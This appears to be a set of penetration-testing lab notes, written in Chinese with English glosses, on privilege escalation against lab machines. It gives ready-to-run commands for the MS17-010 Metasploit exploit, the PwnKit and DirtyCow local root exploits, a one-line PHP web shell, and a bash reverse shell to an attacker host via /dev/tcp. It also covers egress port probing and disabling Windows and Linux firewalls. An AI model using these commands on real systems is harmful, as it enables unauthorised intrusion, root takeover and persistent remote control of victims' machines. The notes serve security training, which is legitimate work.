Penetration Test - Privilege Escalation
===

🔙 [MENU README](../README.md#note)


# iLab
Module 6 
```
Parrot Security       192.168.0.18    172.19.19.18
Windows Server 2019   192.168.0.20
Windows Server 2008   192.168.0.7, 21
SSH Server            192.168.0.70
WordPress             192.168.0.24
```

---

> PayloadsAllTheThings
> https://github.com/swisskyrepo/PayloadsAllTheThings

# MS17-010
Detect and Scan
```bash

nmap 192.168.0.7 -sVC -n -Pn
# 發現port 445 Discover port

nmap 192.168.0.7 -sVC -n -Pn -p445 --script smb-protocols.nse
# 對 port 445深度探測，發現版本smb v1 Deep probing of port 445 revealed version SMB v1.
# SMBv1 有 MS17_010 漏洞 SMBv1 has the MS17_010 vulnerability.

nmap 192.168.0.7 -sVC -n -Pn -p445 --script smb-vuln-ms17-010.nse
# 針對 MS17_010 漏洞 進行探測 Probe for the MS17_010 vulnerability


# Nmap中的Script : ls /usr/share/nmap/scripts/
```
Metasploit
```bash
msfconsole -q # without banner

# set paylaod
msf > search ms17_010
msf > use 2
msf > show options
msf > set rhosts 192.168.0.7
msf > check
msf > exploit  # Attack Success when see "WIN"


# WIN
getuid  # Server username: NT AUTHORITY\SYSTEM
shell
whoami
```

# Sudo
```bash
# su    切換至目標帳號/需要目標帳號密碼 Switch to target account / Target account password required
# sudo  預授權 Pre-authorization
#        是否需要驗證(自己的密碼) Do I need to verify my password?
#        路徑、檔名、參數  ex. /bin/target -i Path, file name, parameters


sudo -l
# (ALL:ALL) ALL

sudo -i
# 直接提權 direct escalation
```
```bash
# 去百科全書查找 Search in the encyclopedia
GTFOBins
```

# PwnKit
低版本Kernel的通殺提權 Low-version kernel's universal privilege escalation
> https://github.com/ly4k/PwnKit
```bash
# Version Check
uname -a

wget https://github.com/ly4k/PwnKit/raw/main/PwnKit
wget https://github.com/ly4k/PwnKit/raw/main/PwnKit32

# Pass1
sudo python3 -m http.server 80
wget 192.168.0.18/PwnKit
# Pass2
scp PwnKit aleksander@192.168.0.70:~/. #dolphin

# 一般kernel exploit希望執行的路徑有寫入權限 Kernel exploits typically require write permissions on the execution path.
# /tmp是不錯的選擇 /tmp is a good choice.
chmod +x PwnKit && ./PwnKit
```

# DirtyCow
```bash
# 更低版本的Linux : Linux Kernel 2.6.22 < 3.9 Lower versions of Linux: Linux Kernel 2.6.22 < 3.9
# https://www.exploit-db.com/exploits/40847
searchsploit -m 40847

# Pass1
sudo python3 -m http.server 80
wget 192.168.0.18/40847.cpp
# Pass2
scp 40847.cpp aleksander@192.168.0.70:~/.

# how to use : head 40847.cpp
g++ -Wall -pedantic -02 -std=c++11 -pthread -o dcow 40847.cpp -lutil
./dcow -s
```
```bash
# https://github.com/FireFart/dirtycow/blob/master/README.md
```

# Egress Busting (Remote Control)
Ubuntu(Wordpress)一句話木馬 Ubuntu (WordPress) One-line backdoor
```bash
# shell.php
<?php system($_GET['cmd']); ?>

curl 192.168.0.24/shell.php?cmd=id
curl -G 192.168.0.24/shell.php --data-urlencode "cmd=id"
# -G : get

# Get Remote Control
nc -vnlp 8888
curl -G 192.168.0.24/shell.php --data-urlencode "cmd=bash -c 'bash -i > /dev/tcp/192.168.0.18/8888 0<&1 2>&1'"
```
Reverse Shell的形成 Shell formation
```bash
# shell
BASH 、 DASH 、ZSH
# shell I/O fild descripter
fd 0  stdin
fd 1  stdout
fd 2  stderr

pidof bash
ls - l /proc/98793/fd
# 觀察: observe:
# 當process運行時會產生一PID，相對的會映射fd到目錄 When a process runs, it generates a PID, which is then mapped to a file descriptor (fd) in the directory.

# ==============================================

# console
tty : 只存在於本機 Exists only on this machine
pty : 遠端模擬tty Remote simulated tty
# console I/O
stdin  0
stdout 1
stderr 2

python2
python2 --version 2> /dev/null
# 觀察 : observe :
# python2其實是把版號是把輸出放在stderr Python 2 actually puts the version number output in stderr.
```
```bash
bash -i > /dev/tcp/192.168.0.18/8888 0<&1 2>&1

#bash -i : 互動 interactive
#>       : 1>    將這台機器的BASH的stdout到socket Put the machine's BASH stdout to a socket.
#0<&1    : 0<fd1 將這台機器的BASH的stdin來源設定為stdout Set the stdin source of this machine's BASH to stdout.
#          但前面已經設定stdout來自socket However, stdout has already been configured to come from the socket.
#2>&1    : 將這台機器的BASH的stderr導向BASH的stdout Direct the BASH stderr of this machine to the BASH stdout.
#          但前面已經設定stdout來自socket However, stdout has already been configured to come from the socket.

#至此所有目標機器上的輸出入都跟socket對接起來 #At this point, all input and output on the target machine are connected to the socket.
```
#Test 可以用來反彈的port Ports that can be used for bounces
```bash
# Attacker
sudo tcpdump -ni eth0 tcp[13]==2

# Victim(with nc)
nc -nz 192.168.0.18 1-10

# Victim(without nc)
echo > /dev/tcp/192.168.0.18/100
for port in {200..210};do (echo > /dev/tcp/192.168.0.18/$port) 2> /dev/null;done
```

---


# Persistent
Windows
```bash
# Display Firewall Setting
netsh advf show allprofiles

# 禁用防火牆 Disable firewall
netsh firewall set opmode disable # old version
netsh advf set allprofiles state off # new version
```
Linux
```bash
# Display iptables Setting
sudo iptables -S

sudo iptables -P INPUT ACCEPT  #允許所有INBOUND #Allow all INBOUND
sudo iptables -P OUTPUT ACCEPT #允許所有OUTBOUND #Allow all OUTBOUND

sudo iptables -F #flush所有防火牆規則 #flush all firewall rules
# 不建議，因為很多靶機其實預設是全擋 Not recommended, because many target drones are actually set to full range by default.
```
